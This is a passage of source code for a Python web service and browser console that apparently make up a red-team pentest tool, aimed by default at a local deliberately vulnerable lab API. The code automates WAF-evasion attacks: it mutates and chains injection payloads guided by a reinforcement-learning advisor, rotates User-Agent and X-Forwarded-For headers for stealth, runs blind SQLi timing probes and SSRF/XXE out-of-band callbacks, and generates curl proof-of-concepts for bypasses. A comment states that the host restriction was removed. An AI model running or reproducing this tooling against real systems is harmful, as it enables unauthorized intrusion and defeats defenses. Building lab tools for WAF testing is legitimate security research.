                family = str(case.get("family") or "SQL_INJECTION")
                baseline_payload = str(case.get("baseline_payload") or "")
                request_type = str(case.get("request_type") or "query")
                bypass_keywords = list(case.get("bypass_keywords") or [])
                current_payload = baseline_payload
                current_action = "baseline_probe"
                current_tech = "none"
                used_techs: list[str] = []
                tried_action_ids: set[str] = set()
                consecutive_blocks = 0
                chain_attempted = False

                # Benign baseline check (Differential Verification) before security probes
                benign_val = "1" if request_type == "path" else "clean_baseline_probe"
                b_method, b_url, b_params, b_json, b_form, b_files, b_content, b_theaders = _build_http_request_parts(target, case, benign_val)
                b_headers = _with_auth(_next_stealth_headers(rotate_ua, xff_rotate))
                for hk, hv in (case.get("replay_headers") or {}).items():
                    b_headers[str(hk)] = str(hv)
                baseline_obs: dict[str, Any] = {"status_code": 0, "length": 0, "body_low": "", "json_keys": set()}
                try:
                    b_resp = await _request_with_auth_retry(
                        b_method, b_url, b_params, b_json, b_form, b_headers, b_files, b_content, b_theaders
                    )
                    b_txt = b_resp.text[:2000]
                    baseline_obs = {
                        "status_code": int(b_resp.status_code),
                        "length": len(b_txt),
                        "body_low": b_txt.lower(),
                        "json_keys": _extract_json_keys(b_txt),
                    }
                except Exception:
                    pass
                last_status_code = baseline_obs["status_code"] or 403

                for attempt in range(1, effective_attempts + 1):
                    round_counter[0] += 1
                    # Chụp số round ngay sau khi tăng: các task song song
                    # (concurrency > 1) cùng tăng round_counter rồi mới đọc
                    # lại ở cuối attempt thì đều đọc ra cùng một số, làm
                    # probeMap.set(p.round, p) ở frontend ghi đè lẫn nhau
                    # và mất probe khỏi Inspector/Export.
                    my_round = round_counter[0]
                    q_ranking: list[dict[str, Any]] = []

                    # Choose mutation after an initial block when strategy != static
                    if attempt > 1:
                        avail_techs = _EVASION_ENGINE.get_available_techniques(family)
                        unused_techs = [t for t in avail_techs if t not in used_techs]
                        selected_tech: str | None = None

                        # Chaining: chặn liên tiếp >= 2 lần (hoặc hết kỹ thuật
                        # đơn) thì ghép chuỗi thay cho đột biến đơn lẻ tiếp.
                        # Tính TRƯỚC khối DQN: nếu vòng này ghép chuỗi thì bỏ
                        # qua recommend() để khỏi "đốt" mất 1 action DQN chưa
                        # hề chạy (đã add vào tried_action_ids nhưng payload
                        # bị mutate_chained() ghi đè).
                        chain_techs = suggest_chain(family, 3) if chain == "auto" and not chain_attempted else []
                        should_chain = bool(chain_techs and (consecutive_blocks >= 2 or not unused_techs))

                        if strategy == "dqn" and _ADVISOR.available and unused_techs and not should_chain:
                            valid_specs = [
                                s
                                for s in get_valid_actions_for_case(
                                    family=family,
                                    phase="evasion",
                                    tried_action_ids=tried_action_ids,
                                    consecutive_blocks=consecutive_blocks,
                                    can_pivot=False,
                                )
                                if s.transformation in unused_techs
                            ]
                            if valid_specs:
                                # Strict black-box RL state: zero internal Blue Team scores supplied
                                state = encode_pentest_state_64d(
                                    phase="evasion",
                                    endpoint_index=idx_case,
                                    total_endpoints=max(len(selected_cases), 1),
                                    family=family,
                                    method=str(case.get("method") or "GET"),
                                    request_type=request_type,
                                    attempt_num=attempt,
                                    max_attempts=effective_attempts,
                                    last_status=last_status_code,
                                    rule_score=0.0,
                                    ml_score=None,
                                    anomaly_score=None,
                                    threat_score=0.0,
                                    dlp_redacted=False,
                                    consecutive_blocks=consecutive_blocks,
                                    tried_action_ids=tried_action_ids,
                                    available_actions=valid_specs,
                                )
                                best_spec, q_ranking = _ADVISOR.recommend(state, valid_specs, top_k=5)
                                current_action = best_spec.action_id
                                tried_action_ids.add(best_spec.action_id)
                                if best_spec.transformation in avail_techs:
                                    selected_tech = best_spec.transformation

                        if should_chain:
                            current_payload, current_tech = _EVASION_ENGINE.mutate_chained(
                                payload=baseline_payload,
                                family=family,
                                techniques=chain_techs,
                            )
                            current_action = f"mutate_chain_{current_tech}"
                            chain_attempted = True
                        else:
                            current_payload, current_tech = _EVASION_ENGINE.mutate(
                                payload=baseline_payload,
                                family=family,
                                technique=selected_tech,
                                used_techniques=used_techs,
                            )
                            if selected_tech is None:
                                current_action = f"mutate_{current_tech}"

                    used_techs.append(current_tech)

                    if delay_ms > 0 or jitter_ms > 0:
                        jitter = random.uniform(0, jitter_ms) if jitter_ms > 0 else 0.0
                        await asyncio.sleep((delay_ms + jitter) / 1000.0)

                    method, req_url, params, json_data, form_data, files_data, req_content, req_theaders = _build_http_request_parts(target, case, current_payload)
                    t0 = time.perf_counter()
                    status_code = 0
                    body_text = ""
                    content_type = ""
                    try:
                        req_headers = _with_auth(_next_stealth_headers(rotate_ua, xff_rotate))
                        for hk, hv in (case.get("replay_headers") or {}).items():
                            req_headers[str(hk)] = str(hv)
                        resp = await _request_with_auth_retry(
                            method, req_url, params, json_data, form_data, req_headers, files_data, req_content, req_theaders
                        )
                        status_code = int(resp.status_code)
                        content_type = resp.headers.get("content-type", "")
                        body_text = resp.text[:2000]
                    except Exception as exc:
                        body_text = str(exc)[:300]
                    latency_ms = round((time.perf_counter() - t0) * 1000.0, 2)

                    last_status_code = status_code
                    verdict = classify_blackbox_verdict(status_code, body_text, bypass_keywords, baseline=baseline_obs)
                    # Xác nhận khai thác: với XSS/traversal/cmd, nhãn theo
                    # keyword heuristic là chưa đủ — verdict được quyết định
                    # bằng bằng chứng trong response (phản chiếu canary,
                    # nội dung file thật, output lệnh thật):
                    #   confirmed -> EXPLOITED (kể cả khi heuristic chỉ nói
                    #   PASSED_WAF, vì phản chiếu/nội dung file/output lệnh
                    #   chính là bằng chứng khai thác);
                    #   không confirmed -> PASSED_WAF (vượt WAF nhưng chưa
                    #   chứng minh khai thác được).
                    # Các verdict khác (BLOCKED, BYPASSED_REDACTED...) giữ
                    # nguyên. SQLi giữ nguyên vì đã có blind/OOB riêng.
                    # Chỉ xác nhận trên 2xx: 403 của WAF echo lại payload
                    # không phải khai thác thành công.
                    confirmed = (
                        confirm_exploitation(family, current_payload, body_text, status_code=status_code, content_type=content_type)
                        if 200 <= status_code < 300
                        else False
                    )
                    if verdict in ("EXPLOITED", "PASSED_WAF") and needs_exploitation_confirmation(family):
                        verdict = "EXPLOITED" if confirmed else "PASSED_WAF"
                    if strategy == "dqn" and attempt > 1:
                        if 200 <= status_code < 300:
                            _ADVISOR.record_feedback(current_action, 0.5)
                        elif status_code in (403, 429):
                            _ADVISOR.record_feedback(current_action, -0.25)

                    totals["sent"] += 1
                    totals["latencies"].append(latency_ms)
                    if verdict == "EXPLOITED":
                        totals["exploited"] += 1
                        totals["bypassed"] += 1
                    elif verdict == "BYPASSED_REDACTED":
                        totals["bypassed"] += 1
                    elif verdict == "PASSED_WAF":
                        totals["passed_waf"] += 1
                    elif verdict == "BLOCKED":
                        totals["blocked"] += 1
                        consecutive_blocks += 1
                    elif verdict == "RATE_LIMITED":
                        totals["rate_limited"] += 1
                    else:
                        totals["other"] += 1

                    avg_lat = round(sum(totals["latencies"]) / len(totals["latencies"]), 2) if totals["latencies"] else 0.0
                    poc_curl = None
                    if verdict in ("EXPLOITED", "BYPASSED_REDACTED", "PASSED_WAF"):
                        try:
                            poc_curl = PoCGenerator.generate_curl_command(
                                method=method,
                                url=req_url,
                                payload=current_payload,
                                param_name=str(case.get("param_name") or ""),
                                request_type=request_type,
                                extra_fields=dict(case.get("extra_fields") or {}),
                                upload_content=case.get("upload_content"),
                            )
                        except Exception:
                            poc_curl = None
                    probe_event = {
                        "round": my_round,
                        "case_index": idx_case + 1,
                        "attempt": attempt,
                        "endpoint": case.get("endpoint"),
                        "method": method,
                        "family": family,
                        "action_id": current_action,
                        "transformation": current_tech,
                        "payload_sent": current_payload[:280],
                        "status_code": status_code,
                        "baseline_status": baseline_obs["status_code"],
                        "latency_ms": latency_ms,
                        "verdict": verdict,
                        "confirmed": confirmed,
                        "content_type": content_type,
                        "body_preview": body_text[:400],
                        "q_ranking": q_ranking,
                        "poc_curl": poc_curl,
                        "summary": {
                            "sent": totals["sent"],
                            "exploited": totals["exploited"],
                            "passed_waf": totals["passed_waf"],
                            "bypassed": totals["bypassed"],
                            "blocked": totals["blocked"],
                            "rate_limited": totals["rate_limited"],
                            "other": totals["other"],
                            "avg_latency_ms": avg_lat,
                        },
                    }
                    yield ("probe", probe_event)

                    if verdict in ("EXPLOITED", "BYPASSED_REDACTED", "PASSED_WAF") or status_code == 0 or status_code in (404, 405, 429):
                        break

                # Kiểm chứng mù / ngoại băng sau vòng đột biến chính của case
                # (chỉ khi case chưa bypass — để xác nhận lỗ hổng mà response
                # không thể hiện trực tiếp).
                case_bypassed = verdict in ("EXPLOITED", "BYPASSED_REDACTED", "PASSED_WAF")
                if blind and not case_bypassed and family.upper() == "SQL_INJECTION":
                    try:
                        benign_payload = "1" if request_type == "path" else "clean_baseline_probe"
                        baseline_samples: list[float] = []
                        for _ in range(2):
                            b_m, b_u, b_p, b_j, b_f, b_files, b_content, b_theaders = _build_http_request_parts(target, case, benign_payload)
                            tb0 = time.perf_counter()
                            await client.request(
                                method=b_m, url=b_u, params=b_p, json=b_j, data=b_f, files=b_files, content=b_content,
                                headers={**_with_auth(_next_stealth_headers(rotate_ua, xff_rotate)), **(b_theaders or {})},
                            )
                            baseline_samples.append((time.perf_counter() - tb0) * 1000.0)
                        baseline_samples.sort()
                        baseline_ms = baseline_samples[len(baseline_samples) // 2]
                        delay_s = 2.0
                        blind_attempts: list[dict[str, Any]] = []
                        blind_confirmed = False
                        for template in DELAY_PAYLOADS.get("SQL_INJECTION", []):
                            probe_payload = template.format(delay=int(delay_s))
                            p_m, p_u, p_p, p_j, p_f, p_files, p_content, p_theaders = _build_http_request_parts(target, case, probe_payload)
                            tp0 = time.perf_counter()
                            await client.request(
                                method=p_m, url=p_u, params=p_p, json=p_j, data=p_f, files=p_files, content=p_content,
                                headers={**_with_auth(_next_stealth_headers(rotate_ua, xff_rotate)), **(p_theaders or {})},
                            )
                            probe_ms = (time.perf_counter() - tp0) * 1000.0
                            verdict_b = time_based_verdict(baseline_ms, probe_ms, delay_s)
                            blind_attempts.append(
                                {"payload": probe_payload, "probe_ms": round(probe_ms, 2), "confirmed": verdict_b}
                            )
                            if verdict_b:
                                blind_confirmed = True
                                break
                        yield ("blind",
                            {
                                "case_index": idx_case + 1,
                                "endpoint": case.get("endpoint"),
                                "family": family,
                                "delay_s": delay_s,
                                "baseline_ms": round(baseline_ms, 2),
                                "confirmed": blind_confirmed,
                                "attempts": blind_attempts,
                            },
                        )
                    except Exception as exc:
                        logger.debug("Blind check failed for case %s: %s", idx_case + 1, exc)

                if oob and not case_bypassed and family.upper() == "SSRF":
                    try:
                        global _OOB_SERVER
                        # Giữ tham chiếu local trong lock: stream khác đổi
                        # server giữa chừng (stop + tạo mới) không được đá
                        # chết socket/callback của stream này.
                        with _OOB_LOCK:
                            if _OOB_SERVER is None:
                                _OOB_SERVER = OOBCallbackServer()
                                _OOB_SERVER.start()
                            oob_srv = _OOB_SERVER
                        token = oob_srv.new_token("ssrf")
                        callback = oob_srv.callback_url(token)
                        o_m, o_u, o_p, o_j, o_f, o_files, o_content, o_theaders = _build_http_request_parts(target, case, callback)
                        await client.request(
                            method=o_m, url=o_u, params=o_p, json=o_j, data=o_f, files=o_files, content=o_content,
                            headers={**_with_auth(_next_stealth_headers(rotate_ua, xff_rotate)), **(o_theaders or {})},
                        )
                        hits = await asyncio.to_thread(oob_srv.wait_for_hit, token, 5.0)
                        yield ("oob",
                            {
                                "case_index": idx_case + 1,
                                "endpoint": case.get("endpoint"),
                                "family": family,
                                "callback_url": callback,
                                "hit": bool(hits),
                                "hits": hits,
                            },
                        )
                    except Exception as exc:
                        logger.debug("OOB check failed for case %s: %s", idx_case + 1, exc)

                # DNS OOB (SSRF/XXE): probe bằng tên miền <token>.<domain>;
                # cần NS trỏ về listener, nếu không thì không hit được.
                if oob_dns_domain and not case_bypassed and family.upper() in ("SSRF", "XXE"):
                    try:
                        # Listener dùng chung theo (host, port): stream B mở
                        # domain/port khác không được stop() server của
                        # stream A đang wait_for_hit() (race cũ ở đây).
                        dns_domain = oob_dns_domain.strip().lower()
                        dns_srv = _get_dns_oob_server(dns_domain, oob_dns_port)
                        dns_token = dns_srv.new_token(family.lower())
                        dns_name = dns_srv.dns_name(dns_token, dns_domain)
                        dns_payload = build_dns_oob_payload(family, dns_name)
                        d_m, d_u, d_p, d_j, d_f, d_files, d_content, d_theaders = _build_http_request_parts(target, case, dns_payload)
                        await client.request(
                            method=d_m, url=d_u, params=d_p, json=d_j, data=d_f, files=d_files, content=d_content,
                            headers={**_with_auth(_next_stealth_headers(rotate_ua, xff_rotate)), **(d_theaders or {})},
                        )
                        dns_hits = await asyncio.to_thread(dns_srv.wait_for_hit, dns_token, 5.0)
                        yield ("dns_oob",
                            {
                                "case_index": idx_case + 1,
                                "endpoint": case.get("endpoint"),
                                "family": family,
                                "dns_name": dns_name,
                                "hit": bool(dns_hits),
                                "hits": dns_hits,
                            },
                        )
                    except Exception as exc:
                        logger.debug("DNS OOB check failed for case %s: %s", idx_case + 1, exc)

            # Dispatch cac case: concurrency=1 chay tuan tu nhu truoc (stream
            # tung probe ngay khi xong); concurrency>1 chay song song qua
            # semaphore, emit SSE cua tung case khi case do xong (as_completed).
            if concurrency <= 1:
                for idx_case, case in enumerate(selected_cases):
                    async for ev_name, ev_data in _run_one_case(idx_case, case, totals, round_counter):
                        yield _sse_frame(ev_name, ev_data)
            else:
                sem = asyncio.Semaphore(concurrency)

                async def _run_guarded(idx_case: int, case: dict[str, Any]) -> list[tuple[str, dict[str, Any]]]:
                    async with sem:
                        return [ev async for ev in _run_one_case(idx_case, case, totals, round_counter)]

                _tasks = [asyncio.create_task(_run_guarded(i, c)) for i, c in enumerate(selected_cases)]
                for _finished in asyncio.as_completed(_tasks):
                    for ev_name, ev_data in await _finished:
                        yield _sse_frame(ev_name, ev_data)
        yield _sse_frame(
            "done",
            {
                "sent": totals["sent"],
                "exploited": totals["exploited"],
                "passed_waf": totals["passed_waf"],
                "bypassed": totals["bypassed"],
                "blocked": totals["blocked"],
                "rate_limited": totals["rate_limited"],
                "other": totals["other"],
                "avg_latency_ms": round(sum(totals["latencies"]) / len(totals["latencies"]), 2) if totals["latencies"] else 0.0,
                "auth": {
                    "used": auth_session is not None,
                    "logged_in": auth_ok,
                    "has_token": bool(auth_session.token) if auth_session else False,
                },
            },
        )

    return StreamingResponse(
        event_gen(),
        media_type="text/event-stream",
        headers={"Cache-Control": "no-cache", "Connection": "keep-alive"},
    )


class LogicRunRequest(BaseModel):
    target_url: str = Field(..., min_length=1, max_length=512)
    endpoint: str = Field(default="/api/v1/vulnerable/users/list/", max_length=512)
    method: str = Field(default="GET", max_length=16)
    tests: list[str] = Field(default_factory=lambda: ["jwt", "csrf", "race", "price", "mass_assignment"])
    token: str | None = Field(default=None, max_length=4096)
    concurrency: int = Field(default=10, ge=1, le=50)
    json_data: dict[str, Any] | None = Field(default=None)
    # Tiền tố proxy của WAF Gateway (mặc định "/api/proxy"): logic probe phải
    # đi qua gateway như luồng tấn công chính. Bắn thẳng API gốc thì gửi "".
    proxy_prefix: str = Field(default="/api/proxy", max_length=64)


@app.post("/api/logic/run")
async def run_logic(req: LogicRunRequest) -> dict[str, Any]:
    """Chạy bộ kiểm thử logic & nghiệp vụ (JWT/CSRF/Race/Price/Mass-assignment).

    Không còn giới hạn host: chạy trên mọi target người vận hành nhập (chỉ
    kiểm thử hệ thống mình có quyền). Trả về report có từng variant + finding.
    """
    target = validate_http_url(req.target_url)
    engine = LogicExploitEngine(base_url=target, timeout=6.0, proxy_prefix=req.proxy_prefix)
    report = await engine.run_logic_suite(
        [{"endpoint": req.endpoint, "method": req.method, "json_data": req.json_data or {}}],
        tests=tuple(req.tests),
        token=req.token,
        concurrency=req.concurrency,
    )
    return report


_CONSOLES_HTML = """<!doctype html>
<html lang="vi">
<head>
  <meta charset="utf-8" />
  <meta name="viewport" content="width=device-width,initial-scale=1" />
  <title>Red Team Black-Box Pentest Console</title>
  <style>
    * { box-sizing: border-box; }
    body {
      margin: 0; font-family: ui-monospace, SFMono-Regular, Menlo, Consolas, monospace;
      background: #090b10; color: #e2e8f0; height: 100vh; display: flex; flex-direction: column;
    }
    header {
      padding: 12px 18px; background: #111520; border-bottom: 1px solid #232a3b;
      display: flex; align-items: center; justify-content: space-between; gap: 12px;
    }
    .brand { display: flex; align-items: center; gap: 10px; font-weight: 700; color: #fb7185; font-size: 14px; }
    .pill { font-size: 11px; padding: 3px 8px; border-radius: 6px; background: #1e1b2e; color: #fda4af; border: 1px solid #881337; }
    .controls {
      padding: 12px 18px; background: #0f131d; border-bottom: 1px solid #1e2433;
      display: grid; grid-template-columns: 1.8fr 1.4fr 1fr 0.9fr 0.55fr 0.65fr auto auto auto; gap: 8px; align-items: end;
    }
    label { display: block; font-size: 10px; color: #94a3b8; margin-bottom: 4px; text-transform: uppercase; }
    input, select {
      width: 100%; padding: 7px 9px; border-radius: 6px; border: 1px solid #2d3748;
      background: #07090e; color: #f8fafc; font-family: inherit; font-size: 12px;
    }
    button {
      padding: 8px 14px; border-radius: 6px; border: 1px solid transparent; cursor: pointer;
      font-family: inherit; font-size: 12px; font-weight: 700;
    }
    .btn-recon { background: #1e293b; color: #38bdf8; border-color: #0369a1; }
    .btn-attack { background: #9f1239; color: #fff; border-color: #fb7185; }
    .btn-stop { background: #334155; color: #cbd5e1; }
    button:disabled { opacity: 0.45; cursor: not-allowed; }
    .capture-bar {
      padding: 8px 18px; background: #0c101a; border-bottom: 1px solid #1e2433;
      display: flex; align-items: center; justify-content: space-between; gap: 10px; font-size: 11px; flex-wrap: wrap;
    }
    .capture-group { display: flex; align-items: center; gap: 8px; flex-wrap: wrap; }
    .btn-sm { padding: 5px 10px; font-size: 11px; border-radius: 5px; }
    .kpis {
      display: flex; gap: 10px; padding: 10px 18px; background: #0b0e16; border-bottom: 1px solid #1e2433; font-size: 12px;
    }
    .kpi { padding: 5px 10px; background: #131826; border: 1px solid #242c40; border-radius: 6px; }
    main { flex: 1; display: grid; grid-template-columns: 1.8fr 1fr; gap: 12px; padding: 12px 18px; min-height: 0; }
    .panel {
      background: #0f131d; border: 1px solid #1f2637; border-radius: 8px; display: flex; flex-direction: column; min-height: 0;
    }
    .panel-title {
      padding: 9px 12px; border-bottom: 1px solid #1f2637; font-size: 11px; font-weight: 700; color: #cbd5e1;
      display: flex; justify-content: space-between;
    }
    .scroll { flex: 1; overflow: auto; }
    table { width: 100%; border-collapse: collapse; font-size: 11px; }
    th, td { padding: 7px 9px; border-bottom: 1px solid #1a2030; text-align: left; vertical-align: top; }
    th { position: sticky; top: 0; background: #131826; color: #94a3b8; font-size: 10px; text-transform: uppercase; }
    tr:hover { background: #161c2c; cursor: pointer; }
    .v-EXPLOITED, .v-BYPASSED_REDACTED, .v-BYPASSED { color: #34d399; font-weight: 700; }
    .v-PASSED_WAF { color: #38bdf8; font-weight: 700; }
    .v-BLOCKED { color: #fb7185; font-weight: 700; }
    .v-RATE_LIMITED { color: #fbbf24; font-weight: 700; }
    .v-REJECTED, .v-NOT_FOUND, .v-SERVER_ERROR, .v-NETWORK_ERROR { color: #94a3b8; }
    .detail-box { padding: 12px; font-size: 11px; space-y: 8px; }
    pre {
      background: #07090e; border: 1px solid #1e2433; border-radius: 6px; padding: 8px;
      white-space: pre-wrap; word-break: break-word; font-size: 11px; max-height: 180px; overflow: auto;
    }
  </style>
</head>
<body>
  <header>
    <div class="brand">
      <span>RED TEAM // BLACK-BOX PENTEST CONSOLE</span>
      <span class="pill">Blind Attacker View (HTTP Only)</span>
    </div>
    <div id="advisor-status" style="font-size:11px;color:#94a3b8">Checking DQN model...</div>
  </header>

  <section class="controls">
    <div>
      <label>Target URL (HTTP Endpoint / Proxy)</label>
      <input id="target_url" value="__DEFAULT_TARGET__" placeholder="http://127.0.0.1:8000" />
    </div>
    <div>
      <label>OpenAPI Spec URL (Optional)</label>
      <input id="spec_url" placeholder="Auto-detect /swagger/v1/swagger.json" />
    </div>
    <div>
      <label>Strategy</label>
      <select id="strategy">
        <option value="dqn">Dueling-DQN (74-D)</option>
        <option value="random">Random Mutator</option>
        <option value="static">Static Replay</option>
      </select>
    </div>
    <div>
      <label>Campaign</label>
      <select id="campaign">
        <option value="all">All OWASP</option>
        <option value="sqli">SQLi</option>
        <option value="xss">XSS</option>
        <option value="traversal">Path Traversal</option>
        <option value="cmd">Command Injection</option>
        <option value="ssrf">SSRF</option>
        <option value="bola">BOLA</option>
        <option value="ssti">SSTI</option>
        <option value="xxe">XXE</option>
        <option value="upload">File Upload</option>
        <option value="brute">Brute-Force</option>
      </select>
    </div>
    <div>
      <label>Attempts</label>
      <input id="max_attempts" type="number" min="1" max="6" value="3" />
    </div>
    <div>
      <label>Delay (ms)</label>
      <input id="delay_ms" type="number" min="0" max="2000" step="50" value="0" />
    </div>
    <button id="btn-recon" class="btn-recon">Recon Target</button>
    <button id="btn-attack" class="btn-attack">Launch Attack</button>
    <button id="btn-stop" class="btn-stop" disabled>Stop</button>
  </section>

  <section class="controls" style="grid-template-columns: 1fr 1fr 1fr 1fr 1fr; border-bottom: 1px solid #1e2433;">
    <div>
      <label>Chaining</label>
      <select id="chain">
        <option value="auto">Auto (chain khi chặn liên tiếp)</option>
        <option value="off">Off (chỉ đột biến đơn)</option>
      </select>
    </div>
    <div>
      <label>Stealth</label>
      <label style="text-transform:none;font-size:12px;color:#e2e8f0"><input id="rotate_ua" type="checkbox" style="width:auto" /> Xoay User-Agent</label>
      <label style="text-transform:none;font-size:12px;color:#e2e8f0"><input id="xff_rotate" type="checkbox" style="width:auto" /> Xoay X-Forwarded-For (lab)</label>
    </div>
    <div>
      <label>Jitter (ms)</label>
      <input id="jitter_ms" type="number" min="0" max="2000" step="50" value="0" />
    </div>
    <div>
      <label>Kiểm chứng mù</label>
      <label style="text-transform:none;font-size:12px;color:#e2e8f0"><input id="blind" type="checkbox" style="width:auto" /> Time-based blind (SQLi)</label>
      <label style="text-transform:none;font-size:12px;color:#e2e8f0"><input id="oob" type="checkbox" style="width:auto" /> OOB callback (SSRF)</label>
    </div>
    <div>
      <label>Logic &amp; nghiệp vụ</label>
      <div style="display:flex;gap:6px">
        <input id="logic_endpoint" value="/api/v1/vulnerable/users/list/" title="Endpoint kiểm thử logic" />
        <select id="logic_method" title="HTTP method cho kiểm thử logic (csrf/race/price/mass chỉ chạy trên POST/PUT/PATCH)" style="width:auto">
          <option value="GET">GET</option>
          <option value="POST">POST</option>
          <option value="PUT">PUT</option>
          <option value="PATCH">PATCH</option>
        </select>
        <input id="logic_proxy_prefix" value="/api/proxy" title="Tiền tố proxy của Gateway — để trống nếu bắn thẳng API gốc (:5000), vì khi đó không có route /api/proxy" style="width:110px" />
        <button id="btn-logic" class="btn-recon btn-sm" style="white-space:nowrap">Run Logic</button>
      </div>
    </div>
  </section>

  <section class="controls" style="grid-template-columns: 1fr 1fr 1fr 1fr 1fr 1fr 1fr; border-bottom: 1px solid #1e2433;">
    <div>
      <label>Login path</label>
      <input id="auth_login" value="/api/v1/vulnerable/auth/login/" title="Endpoint đăng nhập (POST JSON username/password)" />
    </div>
    <div>
      <label>Auth user</label>
      <input id="auth_user" placeholder="tài khoản lab (để trống nếu chỉ dùng token)" />
    </div>
    <div>
      <label>Auth pass</label>
      <input id="auth_pass" type="password" placeholder="mật khẩu (chỉ gửi qua POST /api/auth/login)" />
    </div>
    <div>
      <label>Auth token (tĩnh)</label>
      <input id="auth_token" placeholder="Bearer token có sẵn (nếu có)" />
    </div>
    <div>
      <label>Proxy prefix</label>
      <input id="auth_proxy_prefix" value="/api/proxy" title="/api/proxy khi target là Gateway :8000 — để trống khi bắn thẳng API gốc :5000" />
    </div>
    <div>
      <label>Crawl có auth</label>
      <label style="text-transform:none;font-size:12px;color:#e2e8f0"><input id="crawl" type="checkbox" style="width:auto" /> Crawl đa trang (dùng chung phiên login)</label>
    </div>
    <div>
      <label>Payload variants</label>
      <input id="payload_variants" type="number" min="1" max="5" value="1" />
    </div>
  </section>

  <section class="controls" style="grid-template-columns: 1fr 1fr 1fr 1fr 1fr auto; border-bottom: 1px solid #1e2433;">
    <div>
      <label>Retries (429/5xx)</label>
      <input id="retries" type="number" min="0" max="3" value="1" />
    </div>
    <div>
      <label>Concurrency</label>
      <input id="concurrency" type="number" min="1" max="10" value="1" title="Số case chạy song song (SSE as_completed)" />
    </div>
    <div>
      <label>DNS OOB domain</label>
      <input id="oob_dns_domain" placeholder="oob.example.com (cần NS trỏ về listener)" />
    </div>
    <div>
      <label>DNS OOB port</label>
      <input id="oob_dns_port" type="number" min="1" max="65535" value="53" />
    </div>
    <div>
      <label>Run history</label>
      <button id="btn-runs" class="btn-recon btn-sm" style="white-space:nowrap">Run history (/api/runs)</button>
    </div>
    <div>
      <label>WebSocket probe</label>
      <div style="display:flex;gap:6px">
        <input id="ws_url" placeholder="ws://127.0.0.1:8000/ws/echo" />
        <button id="btn-ws-probe" class="btn-recon btn-sm" style="white-space:nowrap">WS Probe</button>
      </div>
    </div>
  </section>

  <section class="capture-bar">
    <div class="capture-group">
      <span style="color:#94a3b8">Intercept Proxy (Burp-style):</span>
      <button id="btn-open-proxy" class="btn-recon btn-sm">Open Proxy (:8081)</button>
      <span class="kpi">Captured: <b id="k-captured" style="color:#38bdf8">0</b></span>
      <label for="har-file" class="btn-recon btn-sm" style="display:inline-block;margin:0;cursor:pointer;text-transform:none;color:#cbd5e1;border:1px solid #334155">Import .har</label>
      <input id="har-file" type="file" accept=".har,.json" style="display:none" />
      <button id="btn-clear-capture" class="btn-stop btn-sm">Clear Captures</button>
    </div>
    <div class="capture-group">
      <label for="attack-source" style="margin:0">Attack Source:</label>
      <select id="attack-source" style="width:auto;padding:4px 8px;font-size:11px">
        <option value="auto">Auto Recon (OpenAPI / HTML Crawl)</option>
        <option value="captured">Captured Traffic (:8081 / .har)</option>
      </select>
    </div>
  </section>

  <section class="kpis">
    <div class="kpi">Spec Source: <b id="k-spec">-</b></div>
    <div class="kpi">Sent: <b id="k-sent">0</b></div>
    <div class="kpi" style="color:#34d399">Exploited: <b id="k-exploit">0</b></div>
    <div class="kpi" style="color:#38bdf8">Passed WAF (2xx): <b id="k-pass">0</b></div>
    <div class="kpi" style="color:#fb7185">Blocked (403): <b id="k-blocked">0</b></div>
    <div class="kpi" style="color:#fbbf24">Rate Limit (429): <b id="k-429">0</b></div>
    <div class="kpi">Avg RTT: <b id="k-lat">0 ms</b></div>
  </section>

  <main>
    <div class="panel">
      <div class="panel-title">
        <span>Live Black-Box HTTP Probe Log</span>
        <div style="display:flex;align-items:center;gap:8px">
          <button id="btn-export-json" class="btn-recon btn-sm" style="padding:3px 8px">Export JSON</button>
          <button id="btn-export-md" class="btn-recon btn-sm" style="padding:3px 8px">Export MD</button>
          <span id="run-state" style="color:#94a3b8">Idle</span>
        </div>
      </div>
      <div class="scroll">
        <table>
          <thead>
            <tr>
              <th>#</th>
              <th>Method / Endpoint</th>
              <th>Family</th>
              <th>Action / Mutator</th>
              <th>HTTP</th>
              <th>RTT</th>
              <th>Verdict</th>
            </tr>
          </thead>
          <tbody id="probe-rows"></tbody>
        </table>
      </div>
    </div>

    <div class="panel">
      <div class="panel-title"><span>Probe Response &amp; DQN Q(s, a) Inspector</span></div>
      <div class="scroll detail-box" id="inspector">
        <div style="color:#64748b">Click a probe row to inspect raw HTTP payload sent, black-box response body, and DQN Q-values. Zero Blue Team internal scores are visible here.</div>
      </div>
    </div>
  </main>

  <script>
    let es = null;
    const probeMap = new Map();
    const blindOobResults = [];

    async function loadStatus() {
      try {
        const res = await fetch("/api/status");
        const d = await res.json();
        document.getElementById("advisor-status").textContent =
          d.dqn_available ? `Dueling-DQN Ready (${d.dqn_backend}, ${d.state_dim}-D / ${d.action_dim}-A)` : "DQN Fallback Heuristic";
      } catch {
        document.getElementById("advisor-status").textContent = "Console Offline";
      }
    }
    loadStatus();

    function setAttackRunning(running) {
      document.getElementById("btn-attack").disabled = running;
      document.getElementById("btn-recon").disabled = running;
      document.getElementById("btn-stop").disabled = !running;
    }

    async function refreshCaptures() {
      try {
        const res = await fetch("/api/capture/list");
        const d = await res.json();
        document.getElementById("k-captured").textContent = d.count || 0;
        return d;
      } catch {
        return { count: 0, items: [] };
      }
    }
    refreshCaptures();
    window.addEventListener("focus", refreshCaptures);

    document.getElementById("k-captured").parentElement.style.cursor = "pointer";
    document.getElementById("k-captured").parentElement.onclick = async () => {
      const d = await refreshCaptures();
      const lines = (d.items || []).map(x => `${x.method} ${x.path} [${x.request_type}] HTTP ${x.status_code} (${x.source})`).join("\\n");
      document.getElementById("inspector").innerHTML = `
        <div><b>Captured Requests (${d.count}):</b></div>
        <pre>${esc(lines || "No requests captured yet. Click Open Proxy (:8081) and browse target, or Import .har.")}</pre>
      `;
    };

    document.getElementById("btn-open-proxy").onclick = async () => {
      const target_url = document.getElementById("target_url").value.trim();
      await fetch("/api/capture/target", {
        method: "POST",
        headers: {"Content-Type": "application/json"},
        body: JSON.stringify({ target_url })
      });
      const proxyUrl = `${window.location.protocol}//${window.location.hostname}:__PROXY_PORT__/`;
      window.open(proxyUrl, "_blank");
    };

    document.getElementById("har-file").onchange = async (e) => {
      const file = e.target.files[0];
      if (!file) return;
      try {
        const txt = await file.text();
        const res = await fetch("/api/capture/import-har", {
          method: "POST",
          headers: {"Content-Type": "application/json"},
          body: txt
        });
        const d = await res.json();
        if (!res.ok) { alert(d.detail || "Invalid HAR file"); return; }
        document.getElementById("k-captured").textContent = d.count;
        document.getElementById("attack-source").value = "captured";
        document.getElementById("run-state").textContent = `Imported ${d.imported} HAR entries`;
      } catch (err) {
        alert("Failed to import HAR: " + err);
      } finally {
        e.target.value = "";
      }
    };

    document.getElementById("btn-clear-capture").onclick = async () => {
